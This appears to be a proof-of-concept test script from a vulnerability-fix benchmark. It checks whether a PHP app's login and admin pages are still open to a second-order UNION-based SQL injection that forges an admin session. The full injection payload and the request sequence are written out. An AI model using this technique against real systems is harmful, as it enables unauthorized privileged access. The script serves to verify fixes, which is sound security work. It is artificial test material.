"""Variant (class: SQL injection, CWE-89) - UNION forged session, defeats a single-site fix.

Same class, no stacked statements. A ``UNION SELECT`` on ``POST /login.php`` returns a forged row
whose ``Password`` is the public bcrypt hash of ``student`` (so ``password_verify`` passes) and
whose ``ID`` is itself an injection string. ``admin.php`` concatenates that stored ID into
``SELECT ID FROM credential WHERE ID='$userID' AND isAdmin=1``; the ID comments out the
``AND isAdmin=1`` test, so the query returns a row and the flag is printed. Because it uses a single
statement, it still works against a bad fix that only swaps ``mysqli_multi_query`` for
``mysqli_query`` (stacking disabled, input still concatenated) - proving the fix must parameterise
*both* query sites, which the reference fix does.

Contract: as ``poc_target.py`` (argv[1] = edge URL; ARES_RUN_FLAG = fresh flag; verdict is the
last stdout line + exit code; the flag is never printed).
"""
import http.cookiejar
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# Public bcrypt hash of the password "student" (upstream seed), supplied via UNION so the forged
# row's password_verify succeeds. Evaluator-side constant; not shown to an arm.
STUDENT_HASH = "$2y$10$WaAQGaF/GmaHPxrr6Pjvm.2qmKKoUAeaKR2iWeieBezaGYizI9eKC"

# Forged row: ID = "0' OR '1'='1' -- " (comments out admin.php's isAdmin test), Name, Password.
# Single quotes inside the UNION string literals are doubled for SQL.
INJECT = ("zzz' UNION SELECT '0'' OR ''1''=''1'' -- ', 'zzz', '" + STUDENT_HASH + "'-- -")


def session():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def call(opener, path, data=None):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    resp = opener.open(urllib.request.Request(base + path, data=body), timeout=25)  # noqa: S310
    return resp.read().decode("utf-8", "replace")


try:
    op = session()
    call(op, "/login.php", {"username": INJECT, "password": "student"})  # forge the session userID
    body = call(op, "/admin.php")
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
